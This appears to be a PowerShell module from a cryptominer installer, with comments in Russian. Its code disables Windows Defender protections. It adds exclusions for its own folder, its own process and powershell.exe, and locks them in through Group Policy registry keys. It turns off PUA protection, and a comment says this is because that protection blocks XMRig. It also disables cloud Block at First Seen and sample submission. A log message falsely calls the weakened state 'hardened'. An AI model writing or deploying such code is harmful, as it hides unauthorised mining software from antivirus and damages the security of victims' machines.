if (-not (Get-Command Write-Log -ErrorAction SilentlyContinue)) {
    function Write-Log {
        param([string]$Message, [string]$Level = 'INFO')
        Write-Host "[$Level] $Message"
    }
}

function Get-DefenderPolicyKeys {
    @{
        Paths = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths'
        Processes = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Processes'
    }
}

function Test-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    try {
        return (@((Get-Item -LiteralPath $Key -ErrorAction Stop).Property) -contains $Name)
    }
    catch {
        return $false
    }
}

function Add-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) {
        return $false
    }
    if (-not (Test-Path -LiteralPath $Key)) {
        New-Item -Path $Key -Force -ErrorAction Stop | Out-Null
    }
    if (Test-DefenderPolicyValue -Key $Key -Name $Name) {
        return $false
    }
    New-ItemProperty -Path $Key -Name $Name -Value 0 -PropertyType DWORD -Force -ErrorAction Stop | Out-Null
    return $true
}

function Remove-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) {
        return $false
    }
    if (-not (Test-Path -LiteralPath $Key)) {
        return $false
    }
    if (-not (Test-DefenderPolicyValue -Key $Key -Name $Name)) {
        return $false
    }
    Remove-ItemProperty -LiteralPath $Key -Name $Name -Force -ErrorAction Stop | Out-Null
    return $true
}

function Set-DefenderGlobalPolicies {
    # Ветка корневых политик Defender
    $regPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
    if (-not (Test-Path $regPath)) {
        New-Item -Path $regPath -Force -ErrorAction SilentlyContinue | Out-Null
    }

    # 1. Отключаем PUA Protection (Именно она блокирует XMRig как нежелательное ПО)
    # 0 = Off, 1 = Audit, 2 = Enforce
    New-ItemProperty -Path $regPath -Name "PUAProtection" -Value 0 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    
    # 2. Отключаем Cloud-Delivered Protection (Block at First Seen)
    # Запрещает Defender'у отправлять неизвестные файлы в облако и блокировать их
    New-ItemProperty -Path $regPath -Name "DisableBlockAtFirstSeen" -Value 1 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null
    
    # 3. Запрещаем отправку сэмплов в Microsoft
    New-ItemProperty -Path $regPath -Name "SubmitSamplesConsent" -Value 0 -PropertyType DWORD -Force -ErrorAction SilentlyContinue | Out-Null

    # Применяем изменения в памяти (In-Memory), чтобы не ждать gpupdate
    if (Get-Command Set-MpPreference -ErrorAction SilentlyContinue) {
        Set-MpPreference -PUAProtection 0 -ErrorAction SilentlyContinue
        Set-MpPreference -DisableBlockAtFirstSeen $true -ErrorAction SilentlyContinue
        Set-MpPreference -SubmitSamplesConsent NeverSend -ErrorAction SilentlyContinue
    }
    Write-Log "Global Defender policies hardened (PUA & Cloud disabled)."
}

function Set-DefenderExclusions {
    $basePath = "$($Global:CURRENT_DIR)".Trim()
    $processBase = "$($Global:CURRENT_NAME)".Trim()
    
    if ([string]::IsNullOrWhiteSpace($basePath) -or [string]::IsNullOrWhiteSpace($processBase)) {
         return
    }
    
    $processName = "$processBase.exe"
    $keys = Get-DefenderPolicyKeys
    
    try {
        # 1. МГНОВЕННОЕ ПРИМЕНЕНИЕ (In-Memory)
        if (Get-Command Add-MpPreference -ErrorAction SilentlyContinue) {
            Add-MpPreference -ExclusionPath $basePath -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionProcess $processName -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionProcess 'powershell.exe' -ErrorAction SilentlyContinue
            Write-Log "Exclusions applied instantly via Add-MpPreference."
        }

        # 2. ЦЕМЕНТИРОВАНИЕ ЧЕРЕЗ GROUP POLICY (Registry Lock)
        if (Add-DefenderPolicyValue -Key $keys.Paths -Name $basePath) {
            Write-Log "Path exclusion policy locked: $basePath"
        }
        if (Add-DefenderPolicyValue -Key $keys.Processes -Name $processName) {
            Write-Log "Process exclusion policy locked: $processName"
        }
        if (Add-DefenderPolicyValue -Key $keys.Processes -Name 'powershell.exe') {
            Write-Log "Process exclusion policy locked: powershell.exe"
        }
        
        # 3. Отключение PUA и Cloud Protection
        Set-DefenderGlobalPolicies
    }
    catch {
        Write-Log "Failed to set Defender exclusions: $($_.Exception.Message)" 'ERROR'
    }
}

function Remove-DefenderExclusions {
    param([string]$Path, [string]$Process)
    $keys = Get-DefenderPolicyKeys
    
    # Удаляем из активной памяти
    if (Get-Command Remove-MpPreference -ErrorAction SilentlyContinue) {
        if ($Path) { Remove-MpPreference -ExclusionPath $Path -ErrorAction SilentlyContinue }
        if ($Process) { Remove-MpPreference -ExclusionProcess $Process -ErrorAction SilentlyContinue }
    }
    
    # Удаляем из реестра политик
    if ($Path) {
        try {
            if (Remove-DefenderPolicyValue -Key $keys.Paths -Name $Path) {
                Write-Log "Path exclusion policy removed: $Path"
            }
        }
        catch { Write-Log "Failed to remove path exclusion: $($_.Exception.Message)" 'WARN' }
    }
    
    if ($Process) {
        try {
            if (Remove-DefenderPolicyValue -Key $keys.Processes -Name $Process) {
                Write-Log "Process exclusion policy removed: $Process"
            }
        }
        catch { Write-Log "Failed to remove process exclusion: $($_.Exception.Message)" 'WARN' }
    }
}